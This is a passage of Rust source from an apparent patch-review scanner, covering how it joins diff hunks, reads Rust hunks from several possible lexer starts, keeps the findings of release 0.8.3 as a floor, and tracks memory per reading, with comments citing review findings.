    /// and ends before the position, and no other; the hunks choose in the order of the
    /// patch. Whatever a later rule joins, the joins this one makes are made, and read as
    /// they were.
    Lined,
    /// For plain `git apply`, which puts a hunk with no old line at the end of the file and
    /// not between two others: the hunks that have lines on the side choose first, and take
    /// a hunk that has lines there before one that has none. So a hunk with no line on a
    /// side takes no place on that side, as the one before or as the one after, that a hunk
    /// with lines there asks for.
    LinesFirst,
    /// For an applier that goes by the numbers: the hunks stand in the order of their
    /// positions, a hunk with no line on the side between the hunk that ends before its
    /// place and the hunk that begins there. The hunks with no line on the side choose
    /// first (the hunk with lines that ends before their place, else the last free hunk of
    /// their kind written before them), and a hunk with lines then goes after the last of
    /// them.
    Positions,
}

/// The hunk each hunk follows by the positions of one side, if those positions join any:
/// `side` has, for each hunk, the start its header gives on that side and how many lines it
/// has there. A hunk with lines on the side says its first line and, with its count, the line
/// after its last; a hunk with none says the line it stands after. A hunk that is the `top`
/// of its file follows nothing.
///
/// `must`: for plain `git apply`, the hunk each hunk must follow and the hunks that have one
/// that must follow them. Those joins stand, and a number only adds to them. Without it the
/// numbers are taken alone, as an applier takes them for which nothing has to be at the end
/// of the file.
///
/// `hints` says which hunks can be the one before and who chooses first ([`Hints`]). For a
/// position the candidates are the hunks that say they end before it, those with lines on
/// the side first and each kind in the order of the patch, and of them the first is taken
/// that nothing follows yet, that is not the hunk itself and that is not the end of the run
/// the hunk begins. Of two hunks with no line on the side that name one position, the one
/// written first stands first: their numbers say nothing of it.
///
/// **A hint that a later round added never takes away a join an earlier rule made.** Round 15
/// let a hunk with no line on the side stand for the position it names, kept ONE hunk for
/// each position, the first of the patch, and went through the hunks once. So a hunk of
/// added lines written early took the place of the hunk that truly ended there, and two
/// hunks that round 14 joined were read apart (eighth independent review, IR8-M-1:
/// `decoy2.patch`, a trivial assertion that round 14 reported and round 15 did not, and
/// reported again when a number Git never reads was changed; a hunk could also find itself
/// in that place and give up). Now round 14's joins are made by round 14's rule
/// ([`Hints::Lined`]), and beside them the hints of each number are taken in the two ways
/// above: for plain Git a hunk with lines is joined to a hunk with lines whatever hunks
/// with none name the place, and by the numbers alone the hunks with none stand between
/// them.
///
/// What stays: among several hunks that all have lines on the side and all say they end
/// before one position, the first of the patch is taken by the first hunk of the patch that
/// has lines and says it begins there, the second by the second. A number that is false in
/// that way, in a hunk that has lines on that side, is the declared way to part two hunks:
/// a third hunk that says it ends before the line where two touch, written before them, or
/// one that says it begins there, written between them (ninth independent review, IR9-L-4).
/// Written after both, such a hunk takes nothing.
fn hinted_joins(
    side: &[(Option<u32>, u64)],
    top: &[bool],
    must: Option<(&[Option<usize>], &[bool])>,
    hints: Hints,
) -> Option<Vec<Option<usize>>> {
    // The hunks that can stand before a position, by position; for one position those with
    // lines on the side first, each kind in the order of the patch.
    let mut ends: Vec<(u64, bool, usize)> = side
        .iter()
        .enumerate()
        .filter_map(|(index, (start, lines))| {
            let start = (*start)?;
            (hints != Hints::Lined || *lines > 0)
                .then(|| (u64::from(start) + (*lines).max(1), *lines == 0, index))
        })
        .collect();
    ends.sort_unstable();
    let (mut before, mut followed) = match must {
        Some((before, followed)) => (before.to_vec(), followed.to_vec()),
        None => (vec![None; side.len()], vec![false; side.len()]),
    };
    // The run each hunk is in so far, by its first hunk: a hint that would close a ring (a
    // hunk that Git must put after another, named by its number as standing before it) is
    // not taken.
    let mut first: Vec<usize> = (0..side.len()).collect();
    let head = |first: &mut Vec<usize>, mut index: usize| {
        while first[index] != index {
            first[index] = first[first[index]];
            index = first[index];
        }
        index
    };
    for index in 0..side.len() {
        if let Some(earlier) = before[index] {
            first[index] = head(&mut first, earlier);
        }
    }
    // For each place of `ends`, the next place at or after it whose hunk nothing follows yet
    // (the place after the last, when there is none): a patch can name one position in every
    // hunk, and each hunk is passed over once.
    let mut free: Vec<usize> = (0..=ends.len()).collect();
    let next_free = |free: &mut Vec<usize>, mut place: usize| {
        while free[place] != place {
            free[place] = free[free[place]];
            place = free[place];
        }
        place
    };
    for (place, (_, _, index)) in ends.iter().enumerate() {
        if followed[*index] {
            free[place] = place + 1;
        }
    }
    let mut hinted = false;
    // which hunks choose first: `Some(true)` is a turn of those with no line on the side
    let passes: &[Option<bool>] = match hints {
        Hints::Lined => &[None],
        Hints::LinesFirst => &[Some(false), Some(true)],
        Hints::Positions => &[Some(true), Some(false)],
    };
    let turns = passes.iter().flat_map(|pass| {
        side.iter()
            .enumerate()
            .filter(move |(_, (_, lines))| pass.is_none_or(|none| (*lines == 0) == none))
    });
    for (index, (start, lines)) in turns {
        if before[index].is_some() || top[index] {
            continue;
        }
        let Some(start) = start else {
            continue;
        };
        let position = u64::from(*start) + u64::from(*lines == 0);
        let from = ends.partition_point(|(key, _, _)| *key < position);
        let mut place = if hints == Hints::Lined {
            from
        } else {
            next_free(&mut free, from)
        };
        while let Some(&(key, bare, earlier)) = ends.get(place) {
            // Two hunks with no line on the side that name one position say nothing of
            // which stands first there: the order of the patch is the one order they have
            // (and those written later come later in `ends`).
            if key != position || (bare && *lines == 0 && earlier >= index) {
                break;
            }
            if !followed[earlier] && earlier != index && head(&mut first, earlier) != index {
                before[index] = Some(earlier);
                followed[earlier] = true;
                free[place] = place + 1;
                first[index] = head(&mut first, earlier);
                hinted = true;
                break;
            }
            if hints == Hints::Lined {
                break;
            }
            // itself, or the end of the run it begins: neither can be before it
            place = next_free(&mut free, place + 1);
        }
    }
    hinted.then_some(before)
}

/// What the rules find in each hunk of `file` (in the one hunk `only`, when it names one),
/// read alone and in the texts `joined`, under every kind the file is read as
/// ([`FileKind::readings`]): for each hunk, in line order and then the order of
/// [`EvidenceSignal::ALL`], an item once however many kinds, texts and readings find it.
fn file_found(file: &ReviewFile, joined: &[Text], only: Option<usize>) -> Vec<Vec<Hit>> {
    let mut found = file_found_of_kinds(file, joined, only);
    // an inner `#![cfg(…)]` taken to be its file's skips tests only in a file of tests (F2a)
    if !crate::risk::is_test(&file.path) {
        for hits in &mut found {
            hits.retain(|hit| hit.signal != S::TestSkipped || hit.forms != rust_tokens::IN_A_FILE);
        }
    }
    found
}

/// [`file_found`] before a file's own path is applied.
fn file_found_of_kinds(file: &ReviewFile, joined: &[Text], only: Option<usize>) -> Vec<Vec<Hit>> {
    let mut found: Vec<Vec<Hit>> = Vec::new();
    for (place, kind) in FileKind::readings(file).iter().enumerate() {
        let rules: Vec<&Rule> = RULES.iter().filter(|r| kind.admits(r.scope)).collect();
        let of_kind = texts_found(file, joined, kind, &rules, only, place == 0);
        if place == 0 {
            // nearly every file is read as one kind: its table is the answer
            found = of_kind;
            continue;
        }
        for (all, own) in found.iter_mut().zip(of_kind) {
            *all = if all.is_empty() {
                own
            } else {
                unite(all, &own)
            };
        }
    }
    found
}

/// What the rules find in each hunk of `file` (in the one hunk `only`, when it names one) under
/// one kind: in the hunk read alone, in each text of `joined` it stands in and, for Rust, in
/// the reading of release 0.8.3 ([`released_hits`]). For each hunk, in line order and then the
/// order of [`EvidenceSignal::ALL`], an item once however many texts and readings find it,
/// marked `released` when release 0.8.3 reported it (`release`: `kind` is the kind that
/// release read the file as, the first of [`FileKind::readings`]; under any other kind
/// nothing is that release's).
///
/// Every hunk is read alone here, in file order, with nothing kept for it but what it gives:
/// no join takes that reading away, and no list of such texts is held.
fn texts_found(
    file: &ReviewFile,
    joined: &[Text],
    kind: &FileKind,
    rules: &[&Rule],
    only: Option<usize>,
    release: bool,
) -> Vec<Vec<Hit>> {
    let hunks = &file.patch_twin.hunks;
    let language = kind.language;
    let legacy = kind.legacy_rules();
    // The signals that release had a rule for in a file of this kind (it had none for Cargo's
    // files, read since 0.11.0: F2b).
    let had = |signal: EvidenceSignal| {
        RELEASED_RULES
            .iter()
            .any(|r| r.signal == signal && kind.admits(r.scope))
    };
    let mut found: Vec<Vec<Hit>> = vec![Vec::new(); hunks.len()];
    let mut read = |text: &[usize], top: bool| {
        let mut lines: Vec<&PatchLine> = Vec::new();
        // Where each hunk's lines end in `lines`.
        let mut ends = Vec::with_capacity(text.len());
        for index in text {
            lines.extend(hunks[*index].lines.iter());
            ends.push(lines.len());
        }
        let mut hits = text_hits(&lines, top, language, rules)
            .into_iter()
            .peekable();
        // Release 0.8.3 read every hunk alone. Outside Rust its scanner and its rules for the
        // signals it had are the ones of today, so there this reading of a hunk alone is its
        // reading (not a further one: YAML read with its quoted scalars as their content);
        // for Rust it is `released_hits`, below.
        let as_released = release && text.len() == 1 && language != Some(Language::Rust);
        let mut start = 0;
        for (index, end) in text.iter().zip(ends) {
            let mut own = Vec::new();
            while let Some(hit) = hits.next_if(|hit| hit.at < end) {
                own.push(Hit {
                    at: hit.at - start,
                    released: as_released
                        && hit.from_code
                        // the second reading's items are new (KI-394): never that release's
                        && !hit.spelled_only
                        && hit.signal.in_release_0_8_3()
                        && had(hit.signal)
                        // a secret only by the release's own reading: its eleven forms, not
                        // the seven of 0.10.0 or the six of 0.11.2 (KI-337, KI-321)
                        && (hit.signal != S::SecretLike || secret_of_0_8_3(&lines[hit.at].text)),
                    ..hit
                });
            }
            found[*index] = if found[*index].is_empty() {
                own
            } else {
                unite(&found[*index], &own)
            };
            start = end;
        }
    };
    for (index, hunk) in hunks.iter().enumerate() {
        if only.is_none_or(|only| only == index) {
            read(&[index], placed_at_top(file.status, hunk, index == 0));
        }
    }
    for text in joined {
        read(&text.hunks, text.top);
    }
    if language == Some(Language::Rust) {
        for (index, hunk) in hunks.iter().enumerate() {
            if only.is_none_or(|only| only == index) {
                found[index] = unite(&found[index], &released_hits(hunk, &legacy));
            }
        }
    }
    found
}

/// The view a rule reads, with the listed floor exceptions to "nothing scores lower than 0.8.3"
/// (owner decision OD-E, 2026-11-23; T-08): the Rust rule of `check_suppressed` reads the code in
/// every reading, its released rows too, so `#[allow(` in a comment or a string, which switches
/// nothing off, is no suppression. The other two exceptions are in [`tokens_hit`].
fn floor_view(rule: &Rule) -> View {
    if rule.signal == S::CheckSuppressed && rule.scope == Scope::Languages(RUST) {
        View::Code
    } else {
        rule.view
    }
}

/// Whether `text` holds one of a rule's `tokens`, with the second listed floor exception (OD-E):
/// `r#unsafe` is an identifier named `unsafe`, not the keyword, so `unsafe_added` reads the text
/// with each such name blanked ([`without_raw_prefixes`], which the views of this version are
/// read through already; the readings of 0.8.3 and 0.8.4 have their own views). A raw
/// identifier that only begins `r#unsafe` (`r#unsafeunsafe`, `r#unsafeé`) is not that name
/// (KI-360).
///
/// The third listed floor exception (KI-368), for the keyword `unsafe` alone: a Rust identifier
/// that continues `unsafe` past ASCII is that identifier, not the keyword. The Rust rule of
/// `unsafe_added`, in every reading (those of 0.8.3 and 0.8.4 too), reads its token with
/// [`has_rust_token`]: after a character past ASCII that goes on a name (`XID_Continue`,
/// [`crate::lexical::continues_rust_name`]) the token is none (`éunsafe`), and so is it before
/// such a character (`unsafeé`); before the token, only where a character able to start a name
/// began the name (`x; \u{301}unsafe` keeps its token). A non-ASCII character outside
/// `XID_Continue` remains a boundary for this name check. Every release from 0.8.3 to 0.11.2
/// reported such a token.
///
/// Every other Rust rule reads its tokens as 0.11.2 did ([`has_token`]'s ASCII boundaries; lane
/// UNI-3, KI-400). Each token of the Rust `process_spawn`, `network_fetch` and
/// `error_swallowed` token rules holds an identifier a program can import under a longer name (a
/// type, a module, a crate or a variant: `use std::process::Command as 本Command;`), and
/// `本Command::new("sh")` then uses it; the attribute and test token rules (`#[allow(`,
/// `#![allow(`, `#[test]`, `#[tokio::test]`, `#[rstest]`) hold no such identifier. So a
/// character past ASCII beside a token of those three rules does not by itself rule out a
/// match, and a longer name the line alone shows may be an alias (a true item) or an unrelated
/// name (a false one). Lane UNI's join applied to those three rules hid such uses.
fn tokens_hit(rule: &Rule, text: &str, tokens: &[&str]) -> bool {
    let unraw = (rule.signal == S::UnsafeAdded)
        .then(|| without_raw_prefixes(text))
        .flatten();
    let text = unraw.as_deref().unwrap_or(text);
    let rust = rule.scope == Scope::Languages(RUST) && rule.signal == S::UnsafeAdded;
    tokens.iter().any(|t| token_in(text, t, rust))
}

/// What release 0.8.3 found in `hunk` of a Rust file, `legacy` being the rules of that release
/// the file admits ([`FileKind::legacy_rules`]): the hunk alone, through the view of that
/// release ([`legacy_views`]), by the rules that release had ([`legacy_hits`]). It is one of
/// the readings of every Rust hunk, and what keeps this version from reporting less than
/// that release did.
///
/// The scanner that follows the compiler's lexer is right about text read from a known
/// start, and a hunk has none: from a start that is wrong, being exact goes wrong in other
/// places than the old scanner did (review of the port of the new scanner to the released
/// line, LF-H-1: `crates/*/*/Cargo.toml` in the text of a string the hunk began in opens two
/// comments and closes one, and hid a spawn that release 0.8.3 reports). What this reading
/// adds beside true items is what that scanner got wrong and the release also reported:
/// text of strings and comments it took for code. The rules of today that the release did
/// not have (the reader of tokens among them) do not read this view: no released answer
/// depends on them, and through this view they would report the text of a string after a
/// string over lines, which is what round 13 stopped (measured: 5 more false items on this
/// repository's history and 16 on 603 crates read as created files, no true one; and the
/// fuzz target `rust_tokens`, which holds that strings on earlier lines change none of the
/// reader's signals in a created file, fails).
fn released_hits(hunk: &PatchHunk, legacy: &[&Rule]) -> Vec<Hit> {
    legacy_hits(hunk, legacy, &legacy_views(hunk))
}

/// The reading of `hunk` that release 0.8.3 made of a Rust hunk: the hunk alone, each side
/// read from a fresh state by the scanner of that release ([`rust_legacy_views`]).
fn legacy_views(hunk: &PatchHunk) -> Views {
    let mut lines = vec![(None, None); hunk.lines.len()];
    for new_side in [false, true] {
        let other = if new_side {
            PatchLineKind::Removed
        } else {
            PatchLineKind::Added
        };
        let (places, texts): (Vec<usize>, Vec<&str>) = hunk
            .lines
            .iter()
            .enumerate()
            .filter(|(_, line)| line.kind != other)
            .map(|(at, line)| (at, line.text.as_str()))
            .unzip();
        for (at, code) in places.into_iter().zip(rust_legacy_views(&texts)) {
            if new_side {
                lines[at].1 = Some(code);
            } else {
                lines[at].0 = Some(code);
            }
        }
    }
    Views {
        _held: Held::of(lines.len()),
        lines,
        old: true,
        new: true,
        raw_unsafe: Vec::new(),
    }
}

/// What release 0.8.3 found in `hunk` of a Rust file: `views`, its reading of the hunk
/// ([`legacy_views`]), read by the rules of that release ([`LEGACY_RUST_RULES`]). This is
/// `hunk_matches` of commit `d4dbc91`, for Rust. Its answer is united with the others like
/// any reading's, so for the signals that release had, no patch has an item there and none
/// here.
fn legacy_hits(hunk: &PatchHunk, rules: &[&Rule], views: &Views) -> Vec<Hit> {
    let mut found = Vec::new();
    for (at, line) in hunk.lines.iter().enumerate() {
        let (side, number, view) = match line.kind {
            PatchLineKind::Context => continue,
            PatchLineKind::Added => (Side::New, line.new_line, views.lines[at].1.as_deref()),
            PatchLineKind::Removed => (Side::Old, line.old_line, views.lines[at].0.as_deref()),
        };
        let Some(number) = number else { continue };
        let hits = |rule: &Rule| {
            let text = match floor_view(rule) {
                View::Raw => line.text.as_str(),
                View::Code => view.unwrap_or(line.text.as_str()),
            };
            match rule.matches {
                Match::Tokens(tokens) => tokens_hit(rule, text, tokens),
                Match::AnyCode => !text.trim().is_empty(),
                // What this reading finds is as it was (the eighteen forms read since 0.10.0);
                // which of it is the release's is marked below, by 0.8.3's own eleven forms
                // (KI-337). The forms of 0.11.2 are found by the current reading only.
                Match::Secret => released_secret(text),
                // The release had no other kind of rule for Rust.
                Match::Imports(_)
                | Match::EmptyHandler
                | Match::Spaced { .. }
                | Match::LintOff
                | Match::Builds => false,
            }
        };
        for signal in EvidenceSignal::ALL {
            if rules
                .iter()
                .filter(|r| r.signal == signal && r.side == side)
                .any(|r| hits(r))
            {
                found.push(Hit {
                    at,
                    side,
                    signal,
                    number,
                    basis: Basis::Lexical,
                    likely: false,
                    from_code: false,
                    // A secret is the release's only by its own forms (every secret rule
                    // reads the line as it is: [`floor_view`] is `View::Raw` for them).
                    released: signal != S::SecretLike || secret_of_0_8_3(&line.text),
                    read_now: false,
                    forms: rust_tokens::BY_CALL,
                    spelled_only: false,
                });
            }
        }
    }
    found
}

/// One reading of a text: the code view of each of its lines on the old and on the new side
/// (comments and strings blank), `None` on a side the line is not on or this reading does not
/// cover.
///
/// This is what a scan holds beside the patch itself: a second copy of each line of the text
/// for each side the line is on. One reading of one text is alive at a time (a reading is
/// made, read by the rules and dropped before the next), so the most a scan holds is one
/// reading of the longest text of the file, and that can be the whole file when its hunks
/// touch or are joined. Nothing else held this until round 17 (ninth independent review,
/// IR9-L-3 and IR9-L-6: memory was a figure measured for some shapes); now every reading
/// counts its lines while it is alive ([`Held`], [`view_lines_peak`]) and a test holds the
/// sentence above.
struct Views {
    lines: Vec<(Option<String>, Option<String>)>,
    /// Whether this reading covers the old side.
    old: bool,
    /// Whether this reading covers the new side.
    new: bool,
    /// Counts the lines of this reading while it is alive.
    _held: Held,
    /// Where a Rust reading blanked the name `r#unsafe` in code (OD-E): the line, the side (the
    /// new one when true) and the byte of its `r`. Empty for every other reading.
    raw_unsafe: Vec<(usize, bool, usize)>,
}

std::thread_local! {
    /// The lines of the readings alive on this thread now, and the most there have been
    /// since the count was last begun ([`view_lines_peak`]).
    static VIEW_LINES: std::cell::Cell<(u64, u64)> = const { std::cell::Cell::new((0, 0)) };
}

/// The lines of one reading, counted while the reading is alive.
struct Held(u64);

impl Held {
    fn of(lines: usize) -> Self {
        let lines = lines as u64;
        VIEW_LINES.with(|count| {
            let (alive, peak) = count.get();
            count.set((alive + lines, peak.max(alive + lines)));
        });
        Self(lines)
    }
}

impl Drop for Held {
    fn drop(&mut self) {
        VIEW_LINES.with(|count| {
            let (alive, peak) = count.get();
            count.set((alive.saturating_sub(self.0), peak));
        });
    }
}

/// The most lines that readings alive at one time have held on this thread since the last
/// call, which begins the count again. A reading is the code view of a text ([`Views`]): for
/// each line a copy for each side it is on. For tests that hold what a scan keeps in memory:
/// one reading of one text at a time, so never more lines than the longest text of the file
/// has, however many texts a hunk stands in and however many readings a text has.
#[doc(hidden)]
#[must_use]
pub fn view_lines_peak() -> u64 {
    VIEW_LINES.with(|count| {
        let (alive, peak) = count.get();
        count.set((alive, alive));
        peak
    })
}

/// The one reading of a text in a language the shared scanner reads: both sides, each in the
/// state that scanner reached on it.
fn plain_views(lines: &[&PatchLine], language: Option<Language>) -> Views {
    let mut old_state = ScanState::default();
    let mut new_state = ScanState::default();
    let lines: Vec<_> = lines
        .iter()
        .map(|line| {
            let view = |state: &mut ScanState| language.map(|l| code_view(l, &line.text, state));
            match line.kind {
                PatchLineKind::Context => (view(&mut old_state), view(&mut new_state)),
                PatchLineKind::Added => (None, view(&mut new_state)),
                PatchLineKind::Removed => (view(&mut old_state), None),
            }
        })
        .collect();
    Views {
        _held: Held::of(lines.len()),
        lines,
        old: true,
        new: true,
        raw_unsafe: Vec::new(),
    }
}

/// One side of a Rust text: its lines, and what a reading needs to know of it.
struct RustText<'a> {
    /// The place of each of its lines in the text.
    places: Vec<usize>,
    /// The lines.
    texts: Vec<&'a str>,
    /// The side can begin inside something the lines above it opened, and the rules read it:
    /// it is not the top of its file, and the change touches it.
    fragment: bool,
}

impl<'a> RustText<'a> {
    /// The side of `lines` that has no line of kind `other`.
    fn of(lines: &[&'a PatchLine], other: PatchLineKind, top: bool) -> Self {
        let (places, texts) = lines
            .iter()
            .enumerate()
            .filter(|(_, line)| line.kind != other)
            .map(|(at, line)| (at, line.text.as_str()))
            .unzip();
        let changed = lines
            .iter()
            .any(|line| line.kind != other && line.kind != PatchLineKind::Context);
        Self {
            places,
            texts,
            fragment: changed && !top,
        }
    }
}

/// One reading of a Rust text: each side that has a start read whole from it, exactly as the
/// compiler would read that text from there, and never mixed with another reading. A raw
/// identifier reads as the identifier it is ([`without_raw_prefixes`]); where that blanked the
/// name `r#unsafe` in code (OD-E), the place is kept ([`Views::raw_unsafe`]) for the reading of
/// [`rust_reader_items`] (KI-369). With the views, what each side's reading says of its strings
/// (`None` for a side with no start).
fn rust_reading(
    length: usize,
    old: &RustText,
    old_start: Option<RustStart>,
    new: &RustText,
    new_start: Option<RustStart>,
) -> (Views, bool, bool) {
    let mut lines = vec![(None, None); length];
    let mut raw_unsafe = Vec::new();
    let mut read = |side: &RustText, start: Option<RustStart>, new_side: bool| {
        let Some(start) = start else {
            return false;
        };
        let read = rust_side(&side.texts, start);
        for (at, code) in side.places.iter().zip(read.views) {
            each_raw_prefix(&code, |column, name| {
                if name == 8 {
                    raw_unsafe.push((*at, new_side, column));
                }
            });
            let code = without_raw_prefixes(&code).unwrap_or(code);
            if new_side {
                lines[*at].1 = Some(code);
            } else {
                lines[*at].0 = Some(code);
            }
        }
        read.open_over_lines
    };
    let old_carries = read(old, old_start, false);
    let new_carries = read(new, new_start, true);
    let views = Views {
        _held: Held::of(lines.len()),
        lines,
        old: old_start.is_some(),
        new: new_start.is_some(),
        raw_unsafe,
    };
    (views, old_carries, new_carries)
}

/// How many raw-string starts a side is read from at most ([`quote_hash_records`]).
const RAW_STARTS: usize = 4;

/// The counts of `#` with which a raw string that `texts` (the lines of a side) began in can
/// have been opened, lowest first, [`RAW_STARTS`] of them at most.
///
/// A raw string opened with `n` `#` ends at the first quote that at least `n` `#` follow, and
/// its own text may hold any quote with fewer: `href="#top"` in a string opened with two.
/// So in a side that began inside one, the quote that closes it has more `#` after it than
/// any quote before it in the side: it sets a record. The records of a side, in order, are
/// therefore every quote that can be that closing quote, and a reading from inside a raw
/// string with the count of a record ends the string at that record's quote. One reading
/// for each record is exact for every count the string can have been opened with. The
/// quotes are taken from the text as it stands, not from any reading of it: a reading from
/// the wrong start can have the closing quote inside a comment or a character literal.
///
/// Sides of real code have one record or two (measured: see docs/release-notes/0.9.0.md). A side written
/// to have many (`"#`, then `"##`, then `"###`, …) is read for its first [`RAW_STARTS`]
/// records and no further, so that its cost stays that many readings: a raw string that
/// ends at a later record is a declared miss.
///
/// Until 2026-11-15 the count was that of the first quote of the side with any `#`, which
/// is the first record only: a hunk of a plain `git diff` that began inside `r##"…"##`
/// whose text held `href="#top"` and a URL lost every item after the string (seventh
/// independent review, IR7-M-1).
fn quote_hash_records(texts: &[&str]) -> Vec<usize> {
    let mut records = Vec::new();
    let mut most = 0;
    for text in texts {
        let bytes = text.as_bytes();
        let mut at = 0;
        while let Some(quote) = bytes[at..].iter().position(|byte| *byte == b'"') {
            let after = at + quote + 1;
            let hashes = bytes[after..]
                .iter()
                .take_while(|byte| **byte == b'#')
                .count();
            if hashes > most {
                most = hashes;
                records.push(hashes);
                if records.len() == RAW_STARTS {
                    return records;
                }
            }
            at = after + hashes;
        }
    }
    records
}

/// One item one reading of a text found: on the line at `at` of the text (in what
/// [`texts_found`] gives, of its hunk).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[expect(
    clippy::struct_excessive_bools,
    reason = "five marks of one hit, each read alone"
)]
pub(crate) struct Hit {
    at: usize,
    side: Side,
    signal: EvidenceSignal,
    /// The line's number on `side`.
    number: u32,
    basis: Basis,
    /// The reader of tokens gives this panic path the hint `test_likely`.
    likely: bool,
    /// The reading from code found it (the first reading of a text).
    from_code: bool,
    /// Release 0.8.3 reported it ([`Evidence::released`]). No reading sets it but that
    /// release's own: [`texts_found`] does.
    released: bool,
    /// [`Evidence::read_now`]: true where `text_hits` makes it, false where the readings kept
    /// for the floor make theirs (`legacy_hits`, `hits_of_items`); [`unite`] ORs it.
    read_now: bool,
    /// The forms of a panic path ([`rust_tokens::Item::forms`]): a rule of a table reads only
    /// calls; [`unite`] ORs it.
    forms: u8,
    /// Only the second reading of a Python or JavaScript line found it ([`crate::spelled`],
    /// KI-394): an item no release reported, so never marked `released` ([`texts_found`]);
    /// [`unite`] ANDs it, so an item the plain reading finds too is the plain reading's.
    spelled_only: bool,
}

/// Every signal found on a changed line of the text `lines` (`top`: Git must put its first
/// line at the beginning of the file): once per side, signal and line however many rules,
/// tokens or readings find it, in line order and then [`EvidenceSignal::ALL`] order, with the
/// highest [`Basis`] among what matched.
///
/// A text in a language the shared scanner reads has one reading. A Rust text has one for each
/// start its sides can have. Each is whole (every line of a side read in order from one stated
/// start, exactly as the compiler would read that text from there), each is read by every rule
/// on its own ([`view_matches`]), and what the readings find is united here: an item any of
/// them finds is an item. The bytes of two readings are never united (fifth independent
/// review, IR5-H-1: united bytes showed a comment's text between the tokens of a call, and the
/// call was not found). One reading is made, read and dropped before the next is made: what is
/// kept between them is what they found (sixth independent review, IR6-L-2: with all the
/// readings of a hunk held at once, a three-megabyte fragment took 389 MiB where one reading
/// takes 159).
///
/// The starts of a side:
///
/// - **From code**, always. At the top of the file ([`placed_at_top`]) this is the only
///   reading, and a shebang line there is passed over as the compiler passes over it: such a
///   text is read exactly as the compiler reads it, with nothing guessed. So a patch made
///   with full context (`git diff -U<large>`), whose every hunk reaches the top of its file,
///   has no unknown start at all.
///
/// A side that is not the top of its file and that the change touches (the rules read changed
/// lines only) does not say what the lines above it left open, and is also read:
///
/// - **From the top of a file**, when its first line is a shebang by the compiler's rule: the
///   old position says where Git starts to look for the hunk, not where it finds it, and a
///   hunk that says line 3 is applied at line 1 if its old lines are there. (Read from code,
///   `#!/usr/bin/env run /*` opens a comment; at the top of a file it is no Rust at all.)
/// - **From inside one block comment.** Inside a comment a line `// */ call(); /*` is a call.
/// - **From inside an ordinary string**, when its reading from code carries anything over a
///   line end: a string, a raw string or a block comment. A side that began in a string has
///   its closing quote taken for an opener, and from there on the reading from code has each
///   string's text for code and the code between for strings; or the string's text opens a
///   comment (`crates/*/*/Cargo.toml` opens two and closes one) and the rest of the side is
///   comment. Either way that reading carries something over a line end. It is not told
///   from the end of the side alone: a hunk between two strings over lines (the closing line
///   of one above its change, the opening line of the next below) ends, read from code, in
///   code (sixth independent review, IR6-H-2: every item of such a hunk was lost, `#[ignore]`
///   on a test among them), and one whose string text opens a comment ends in a comment
///   (the review of the port of the scanner to the released line, LF-H-1).
/// - **From inside a raw string**, on the same condition, when the side holds a quote with `#`
///   straight after it. A raw string takes no escapes, and ends at the first quote that as
///   many `#` follow as opened it; its own text may hold quotes with fewer. So the quote
///   that closes the string a side began in has more `#` after it than any quote before it,
///   and the side is read once for each such record ([`quote_hash_records`], at most
///   [`RAW_STARTS`] readings): each is right for the counts that end at its quote. (Read as
///   an ordinary string, a raw string whose text ends in a backslash does not end at its
///   closing quote.)
///
/// Every hunk of a Rust file is read once more as release 0.8.3 read it ([`released_hits`]).
///
/// What no reading covers is in the module `rust_tokens`: a side that begins two or more
/// comments deep; one that begins in a string and carries nothing over a line end when read
/// from code; a raw string opened with no `#` whose closing quote follows a backslash; a raw
/// string that ends at a later record than the readings go to.
///
/// The hint `test_likely` of a panic path is the one the reading from code gives when that
/// reading finds it; when only other readings find it, it has the hint only if each of them
/// gives it.
fn text_hits(
    lines: &[&PatchLine],
    top: bool,
    language: Option<Language>,
    rules: &[&Rule],
) -> Vec<Hit> {
    if language != Some(Language::Rust) {
        let views = plain_views(lines, language);
        let found = view_matches(lines, language, rules, &views, true);
        // YAML is read a second time with each quoted scalar as its content ([`scalar_views`]),
        // and what the two readings find is united: the first reading stays as it was, so no
        // line has fewer items than before (S3.18).
        if language == Some(Language::Yaml)
            && let Some(scalars) = scalar_views(views)
        {
            return unite(
                &found,
                &view_matches(lines, language, rules, &scalars, false),
            );
        }
        return found;
    }
    let old = RustText::of(lines, PatchLineKind::Added, top);
    let new = RustText::of(lines, PatchLineKind::Removed, top);
    let from_code = Some(if top {
        RustStart::FileStart
    } else {
        RustStart::Code
    });
    let (views, old_carries, new_carries) =
        rust_reading(lines.len(), &old, from_code, &new, from_code);
    let mut united = view_matches(lines, language, rules, &views, true);
    drop(views);
    for (old_start, new_start) in further_starts(&old, old_carries)
        .into_iter()
        .zip(further_starts(&new, new_carries))
    {
        if old_start.is_none() && new_start.is_none() {
            continue;
        }
        let (views, _, _) = rust_reading(lines.len(), &old, old_start, &new, new_start);
        let found = view_matches(lines, language, rules, &views, false);
        united = unite(&united, &found);
    }
    united
}

/// `views`, a reading of a YAML text, read again as YAML reads a key and its value
/// ([`scalar_reading`]): each line that reads otherwise in its place, every other line blank
/// (a further reading skips a blank line). `None` when no line reads otherwise. The reading
/// is changed where it stands, so one reading of the text is alive at a time.
fn scalar_views(mut views: Views) -> Option<Views> {
    let mut any = false;
    for view in views
        .lines
        .iter_mut()
        .flat_map(|(old, new)| [old, new])
        .flatten()
    {
        match scalar_reading(view) {
            Some(read) => (*view, any) = (read, true),
            None => view.clear(),
        }
    }
    any.then_some(views)
}

/// The further starts of one side of a Rust text, in the order they are read; `carries` says
/// that its reading from code has something open over a line end. See [`text_hits`].
fn further_starts(side: &RustText, carries: bool) -> [Option<RustStart>; 3 + RAW_STARTS] {
    let in_string = side.fragment && carries;
    let mut starts = [None; 3 + RAW_STARTS];
    starts[0] = (side.fragment && rust_shebang(&side.texts)).then_some(RustStart::FileStart);
    starts[1] = side.fragment.then_some(RustStart::Comment);
    starts[2] = in_string.then_some(RustStart::Str);
    if in_string {
        for (start, hashes) in starts[3..].iter_mut().zip(quote_hash_records(&side.texts)) {
            *start = Some(RustStart::RawStr(hashes));
        }
    }
    starts
}

/// What two readings found, each in line order and then signal order, as one list in that
/// order: an item of both once, with the higher basis, and released if either says so. Its hint is that of the reading from
/// code if one of the two is that (it sees the attribute above the call where another
/// reading, begun inside a comment or a string, may not), and else the hint only if both
/// give it.
fn unite(one: &[Hit], other: &[Hit]) -> Vec<Hit> {
    let mut united = Vec::with_capacity(one.len().max(other.len()));
    let (mut a, mut b) = (one.iter().peekable(), other.iter().peekable());
    loop {
        let order = match (a.peek(), b.peek()) {
            (Some(x), Some(y)) => (x.at, x.side, x.signal).cmp(&(y.at, y.side, y.signal)),
            (Some(_), None) => std::cmp::Ordering::Less,
            (None, Some(_)) => std::cmp::Ordering::Greater,
            (None, None) => return united,
        };
